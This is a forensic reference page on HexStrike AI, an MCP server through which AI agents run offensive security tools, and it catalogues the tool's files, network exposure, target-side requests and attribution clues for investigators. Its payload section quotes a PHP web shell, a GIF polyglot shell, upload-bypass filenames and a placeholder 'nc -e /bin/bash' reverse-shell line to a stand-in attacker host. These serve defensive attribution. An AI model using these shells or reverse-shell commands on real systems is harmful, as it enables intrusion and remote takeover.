# HexStrike AI

[0x4m4/hexstrike-ai](https://github.com/0x4m4/hexstrike-ai) at
[`d689933ff579d839c676c82b231f8e98326c5f04`](https://github.com/0x4m4/hexstrike-ai/commit/d689933ff579d839c676c82b231f8e98326c5f04)
(2026-08-03, no tag). HexStrike AI is a Flask server, `hexstrike_server.py` (17,289 lines), that
runs security tools for an AI client on the server's own host, and an MCP client,
`hexstrike_mcp.py`, that any MCP-capable agent loads. (MCP, the Model Context Protocol, is the
standard way an AI agent calls an outside tool.) The server builds one command string per call and
runs it through a shell
([hexstrike_server.py:5272-5279](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L5272-L5279)).
The file is too large to have been read line by line; a template in a part not listed here is not
excluded.

## Operator host

### Log and scratch folders

- `hexstrike.log`, opened in append mode in the folder the server was started in, beside the
  console log; without write permission the server logs to the console only
  ([hexstrike_server.py:74-90](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L74-L90)).
  Each command gets a line `EXECUTING: <command>`
  ([hexstrike_server.py:6872](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L6872)),
  so the log holds every command the AI sent.
- `/tmp/hexstrike_envs/<env name>`, Python virtual environments for scripts, never removed
  ([hexstrike_server.py:5708](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L5708)),
  and `/tmp/hexstrike_files/`, the file API's folder
  ([hexstrike_server.py:8931](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L8931)).
  Every script sent to `/api/python/execute` is written there as `script_<unix time>.py` and
  deleted after its run; other files stay
  ([hexstrike_server.py:14498-14527](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14498-L14527)).
- The MCP client keeps no files; it logs to stderr
  ([hexstrike_mcp.py:125](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L125)).
  Nothing in either Python file reads `HOME`, `XDG_*`, `APPDATA`, `expanduser` or `Path.home`
  (`git grep` over `*.py`).

### Fixed files under the temp folder

All on the server's host; the code has no platform branches, so the paths are Linux paths.

| Path | What it holds | Removed | Source |
| --- | --- | --- | --- |
| `/tmp/mcp_msf_resource.rc` | Metasploit resource script: `use <module>`, `set <key> <value>`, `exploit` | right after the run; left if the process dies mid-run | [hexstrike_server.py:11070-11082](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11070-L11082) |
| `/tmp/pacu_commands.txt` | commands piped to `pacu` | no | [hexstrike_server.py:10682](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10682) |
| `/tmp/gdb_commands.txt`, `/tmp/r2_commands.txt`, `/tmp/gdb_peda_commands.txt` | debugger scripts | after the run | [hexstrike_server.py:11982-11997](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11982-L11997), [hexstrike_server.py:12025-12040](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12025-L12040), [hexstrike_server.py:12465-12488](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12465-L12488) |
| `/tmp/pwntools_exploit.py`, `/tmp/angr_analysis.py` | exploit and analysis scripts | no | [hexstrike_server.py:12311](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12311), [hexstrike_server.py:12515](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12515) |
| `/tmp/hexstrike_screenshot_<unix time>.png` | browser-agent screenshots | no | [hexstrike_server.py:13687](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L13687), [hexstrike_server.py:14189](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14189) |
| `/tmp/ghidra_projects/<project>` | Ghidra headless project | not determined | [hexstrike_server.py:12271](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12271) |
| `/tmp/autorecon_<target>`, `/tmp/autorecon` | AutoRecon output | no | [hexstrike_server.py:1294](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L1294), [hexstrike_server.py:11629](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11629) |
| `/tmp/prowler_<provider>`, `/tmp/prowler_output`, `/tmp/scout-suite_<provider>`, `/tmp/scout-suite`, `/tmp/docker-bench-results.json`, `/tmp/kube-bench-results.<format>` | cloud and container audit reports | no | [hexstrike_server.py:1387](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L1387), [hexstrike_server.py:1404](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L1404), [hexstrike_server.py:10498](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10498), [hexstrike_server.py:10588](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10588), [hexstrike_server.py:10773](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10773), [hexstrike_server.py:10793](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10793) |
| `/tmp/foremost_output`, `/tmp/bulk_output`, `/tmp/outguess_output` | file carving and steganography output | no | [hexstrike_server.py:3559](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L3559), [hexstrike_server.py:3577](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L3577), [hexstrike_server.py:16469](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L16469) |

A tool started without an output flag writes nothing to disk through the server: its output comes
back in the HTTP reply and, when the server runs in a terminal, in the log. Each tool is a child of
the Python server process run through `sh -c`, so process records show the server as the parent
(inference from the shell call; see [Process creation](../os-traces.md#process-creation)).

### Network exposure and the Kali package

- Upstream, the server binds every interface: `app.run(host="0.0.0.0", ...)`
  ([hexstrike_server.py:17289](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L17289)).
  `HEXSTRIKE_HOST` is read into `API_HOST`, default `127.0.0.1`, but only printed in the banner
  ([hexstrike_server.py:98-99](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L98-L99)).
- Kali packages this commit as `hexstrike-ai` `0.0~git20260803.d689933-0kali1`
  ([debian/changelog](https://gitlab.com/kalilinux/packages/hexstrike-ai/-/raw/kali/master/debian/changelog),
  fetched 2026-12-13). Its files go to `/usr/share/hexstrike-ai/` and two wrappers to `/usr/bin/`
  ([debian/hexstrike-ai.install](https://gitlab.com/kalilinux/packages/hexstrike-ai/-/raw/kali/master/debian/hexstrike-ai.install),
  fetched 2026-12-13). The server wrapper runs
  `cd /usr/share/hexstrike-ai/ && python3 hexstrike_server.py "$@"`
  ([debian/helper-scripts/hexstrike_server](https://gitlab.com/kalilinux/packages/hexstrike-ai/-/raw/kali/master/debian/helper-scripts/hexstrike_server),
  fetched 2026-12-13), so `hexstrike.log` is written there when the account may write to that
  folder, and otherwise goes to the console only (inference from the wrapper and the log call).
- Kali's
  [Override-bind-interface.patch](https://gitlab.com/kalilinux/packages/hexstrike-ai/-/raw/kali/master/debian/patches/Override-bind-interface.patch)
  (fetched 2026-12-13) says "the server binds to all network interfaces by default" and changes the
  call to `host=API_HOST`, so Kali's build listens on `127.0.0.1` unless `HEXSTRIKE_HOST` says
  otherwise. Its
  [mcp-path.patch](https://gitlab.com/kalilinux/packages/hexstrike-ai/-/raw/kali/master/debian/patches/mcp-path.patch)
  (fetched 2026-12-13) points the sample MCP client file at
  `/usr/share/hexstrike-ai/hexstrike_mcp.py` and `http://127.0.0.1:8888`.
- The package installs no settings file and no service unit (the install file above names none).

### Client files that name the server

The README tells users to add the client to an MCP client's settings; the shipped sample
`hexstrike-ai-mcp.json` has `"alwaysAllow": []`, `"timeout": 300` and
`--server http://IPADDRESS:8888`
([hexstrike-ai-mcp.json:3-12](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike-ai-mcp.json#L3-L12)).
In a real settings file, `--server` names the host where commands ran; the client's default is
`http://127.0.0.1:8888`
([hexstrike_mcp.py:143](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L143)).
The agent that loaded the client keeps the tool calls, with their arguments, in its own transcript.

### Relocation

| Method | Name | Moves | Replaces | Source |
| --- | --- | --- | --- | --- |
| Working directory | `hexstrike.log` | the server log follows the folder the server was started in | none | [hexstrike_server.py:74-81](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L74-L81) |
| Tool parameters | `output_dir`, `report_dir`, `output_file` | a scanner's output folder, per call | the `/tmp` defaults in the table above | [hexstrike_mcp.py:422](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L422), [hexstrike_mcp.py:493](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L493), [hexstrike_mcp.py:655](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L655) |
| Environment variable | `HEXSTRIKE_PORT` | the API port; not a store | `8888` | [hexstrike_server.py:98](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L98) |
| Command-line flag | `--port` | the API port; not a store | `8888` | [hexstrike_server.py:17260-17270](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L17260-L17270) |
| Environment variable | `HEXSTRIKE_HOST` | upstream: only the banner; Kali: the bind address | `127.0.0.1` | [hexstrike_server.py:99](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L99), [hexstrike_server.py:17289](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L17289) |
| Environment variable | `DEBUG_MODE` | Flask debug output; not a store | off | [hexstrike_server.py:6663](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L6663) |
| Command-line flag (client) | `--server URL` | which server the client calls; not a store | `http://127.0.0.1:8888` | [hexstrike_mcp.py:5418-5423](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L5418-L5423) |

No variable moves the log or the `/tmp` folders.

## Victim host

### Requests the server sends itself

Most traffic comes from the tools the server starts. A few code paths send requests of their own;
two set a User-Agent that names the tool.

| Code path | What a target sees | Source |
| --- | --- | --- |
| HTTP testing framework (route `/api/tools/http-framework`) | User-Agent `HexStrike-HTTP-Framework/1.0 (Advanced Security Testing)`; spider of 3 levels and 100 pages; intruder payload ``'"<>`, ${7*7}`` (a quote, angle brackets, a backtick and a template expression), at most 100 requests | [hexstrike_server.py:13285-13288](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L13285-L13288), [hexstrike_server.py:13438-13444](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L13438-L13444), [hexstrike_server.py:13556](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L13556), [hexstrike_server.py:14072-14073](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14072-L14073) |
| Browser agent (route `/api/tools/browser-agent`) | headless Chrome with User-Agent `HexStrike-BrowserAgent/1.0 (Security Testing)` and `--disable-web-security`, `--ignore-certificate-errors`; window 1920x1080 | [hexstrike_server.py:13640-13654](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L13640-L13654) |
| Browser agent active test | GET forms only, up to 5 forms and 3 inputs each, every value set to `<hexstrikeXSSTest123>`; sent by the `requests` library, so without the Chrome User-Agent | [hexstrike_server.py:13819-13850](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L13819-L13850) |
| Fallback when a tool fails | TCP connects to ports 21, 22, 23, 25, 53, 80, 110, 143, 443, 993, 995 (2 s timeout); HEAD requests to `/admin`, `/login`, `/api`, `/wp-admin`, `/phpmyadmin`, `/robots.txt` (5 s timeout); one GET for a header check | [hexstrike_server.py:2307-2383](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L2307-L2383) |
| GraphQL scanner | three `curl -s -X POST` bodies: an introspection query, a query nested 10 levels deep around the word `field`, and a batch of 10 `{"query":"{field}"}` | [hexstrike_server.py:14905](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14905), [hexstrike_server.py:14925-14942](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14925-L14942), [hexstrike_server.py:14954-14970](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14954-L14970) |
| JWT analyzer | `curl -s -H 'Authorization: Bearer <token>'` with a token whose header is `{"alg":"none","typ":"JWT"}` and an empty signature | [hexstrike_server.py:15094-15101](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L15094-L15101) |
| Payload test | `curl -s '<target>?test=<payload>'`, or a POST of `test=<payload>` | [hexstrike_server.py:14796-14801](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14796-L14801) |

A request sent with `requests` or `curl` and no User-Agent set carries that library's default.

### Scanner command lines the routes build

| Route | Command and defaults | Source |
| --- | --- | --- |
| `/api/tools/nmap` | `nmap -sCV -T4 -Pn <target>` | [hexstrike_server.py:10327-10352](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10327-L10352) |
| `/api/tools/nmap-advanced` | `-sS -T4`; with stealth `-T2 -f --mtu 24`; `--script=default,discovery,safe` unless other scripts are named | [hexstrike_server.py:11568-11616](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11568-L11616) |
| `/api/tools/gobuster`, `/api/tools/dirb` | wordlist `/usr/share/wordlists/dirb/common.txt`; gobuster mode `dir` | [hexstrike_server.py:10377-10404](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10377-L10404), [hexstrike_server.py:10957-10975](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10957-L10975) |
| `/api/tools/ffuf` | `ffuf -u <url>/FUZZ -mc 200,204,301,302,307,401,403`, same wordlist | [hexstrike_server.py:11239-11270](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11239-L11270) |
| `/api/tools/sqlmap` | `sqlmap -u <url> --batch` | [hexstrike_server.py:11016-11037](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11016-L11037) |
| `/api/tools/hydra` | `hydra -t 4` | [hexstrike_server.py:11093-11133](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11093-L11133) |
| `/api/tools/nikto`, `/api/tools/nuclei`, `/api/tools/wpscan` | no added flags | [hexstrike_server.py:10987-11004](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10987-L11004), [hexstrike_server.py:10429-10459](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10429-L10459), [hexstrike_server.py:11184-11201](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11184-L11201) |
| `/api/tools/feroxbuster`, `/api/tools/dirsearch`, `/api/tools/masscan` | 10 threads; extensions `php,html,js,txt,xml,json` and 30 threads; ports `1-65535` at `--rate=1000` | [hexstrike_server.py:12677-12696](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12677-L12696), [hexstrike_server.py:12807-12829](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12807-L12829), [hexstrike_server.py:11525-11555](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11525-L11555) |
| `/api/tools/metasploit` | `msfconsole -q -r /tmp/mcp_msf_resource.rc` | [hexstrike_server.py:11049-11077](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11049-L11077) |

The MCP client sends its own defaults: its nmap call is `nmap -sV <target>`, because it always
sends `scan_type` `-sV` and an empty `additional_args`, which override the route's
([hexstrike_mcp.py:284-306](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L284-L306)).

Three behaviors shape a target's logs:

- **Smart scan.** `POST /api/intelligence/smart-scan` runs up to 5 tools at once in a thread pool
  ([hexstrike_server.py:9672-9690](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L9672-L9690)).
  For a web target the first five in its fixed table are nmap, gobuster, nuclei, nikto and sqlmap
  ([hexstrike_server.py:584-607](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L584-L607)).
  Each tool's function has its own defaults when a value is missing: nmap `-sV`, gobuster
  `dir` with `/usr/share/wordlists/dirb/common.txt`, and sqlmap `--batch --random-agent`
  ([hexstrike_server.py:9825-9898](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L9825-L9898)).
  The smart scan fills those values from the parameter optimizer, which is on by default
  ([hexstrike_server.py:579](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L579), [hexstrike_server.py:1003-1010](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L1003-L1010)): its base parameters for nmap
  are `-sS` on ports `1-1000`, and for gobuster `dir` with
  `dirbuster/directory-list-2.3-medium.txt`
  ([hexstrike_server.py:4740-4756](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L4740-L4756)); its `normal` profile, the one the smart scan
  gets, then sets nmap to `-sS -sV` with `--max-retries 2`
  ([hexstrike_server.py:4645-4656](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L4645-L4656), [hexstrike_server.py:4702-4728](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L4702-L4728)).
  Worked out from the code, not run: the smart scan's nmap is
  `nmap -sS -sV -p 1-1000 --max-retries 2 <target>`, its gobuster uses
  `directory-list-2.3-medium.txt`, and its sqlmap gets no `additional_args` from the optimizer,
  so it keeps `--batch --random-agent`.
  `--random-agent` means the smart scan's sqlmap does not carry sqlmap's own User-Agent.
- **Retries.** A failed nmap, gobuster, nuclei, feroxbuster or ffuf run is repeated up to 3 times
  with a pause, each time with gentler flags appended, such as `-T2` for nmap
  ([hexstrike_server.py:8728-8732](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L8728-L8732),
  [hexstrike_server.py:1934-1957](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L1934-L1957)).
- **Cache.** Results are cached by command for 30 minutes, so an identical command in that time may
  not reach the target
  ([hexstrike_server.py:5213](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L5213)).

### Payloads, callbacks and files

The server uploads no file to a target and creates no account. It returns test material that a
model may send:

- an upload test set, `simple_php_shell.php` (`<?php system($_GET['cmd']); ?>`), `asp_shell.asp`,
  `jsp_shell.jsp`, the bypass names `shell.php.txt`, `shell.php%00.txt`, `shell.PhP`, `shell.php.`,
  and `polyglot.jpg` (`GIF89a<?php system($_GET['cmd']); ?>`)
  ([hexstrike_server.py:2719-2738](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L2719-L2738),
  [hexstrike_server.py:10233-10258](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10233-L10258));
  on a victim, look for the `cmd` parameter and the `GIF89a<?php` header;
- exploit templates whose web code-execution template sets
  `User-Agent: Mozilla/5.0 (Compatible Exploit)`
  ([hexstrike_server.py:7092-7100](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L7092-L7100));
- payload lists with the placeholder `| nc -e /bin/bash attacker[.]com 4444`
  ([hexstrike_server.py:14592-14598](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14592-L14598)).

No callback service is built in. A nuclei run uses nuclei's own interactsh behavior (see
[nuclei and interactsh](../scanners.md#nuclei-and-interactsh)). Reverse shells, persistence and cleanup exist only
in what a model passes to `/api/command`, a Metasploit option or a script. The MCP client's one
persistence-related tool reads the Windows Run key and writes nothing
([hexstrike_mcp.py:4342](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L4342)).

## Attribution

Two User-Agents name the tool: `HexStrike-HTTP-Framework/1.0 (Advanced Security Testing)` and
`HexStrike-BrowserAgent/1.0 (Security Testing)`. They appear only when the model calls those two
routes. So do the marker `<hexstrikeXSSTest123>` and, after a failed tool, the 11-port and six-path
fallback probe. Everything else is a scanner default shared with MCP-Kali-Server and with a person
at a Kali shell: `dirb/common.txt` across several scanners, `hydra -t 4`, `sqlmap --batch`. Signs of
an automated run (inference): five scanners starting in the same second (the smart scan), and the
same scan repeated at a lower rate after a timeout. On the operator host, `hexstrike.log` and
`/tmp/mcp_msf_resource.rc` name the tool; MCP-Kali-Server's file is `/tmp/mks_msf_resource.rc`.

## Confidence

High for the operator-host paths and the fixed request values, which are constants in source.
Medium for the route table: the server file was read through its routes, not line by line. Not
determined: what a real server writes; whether the account running Kali's wrapper can write
`/usr/share/hexstrike-ai/hexstrike.log`; what the README and tool descriptions suggest to a model.

**No catalog line:** the tool keeps nothing under a home. Its log follows the working directory and
its scratch files sit under `/tmp`, outside every home, where no catalog line reaches
([What to copy by hand](../../docs/coverage.md#what-to-copy-by-hand)).
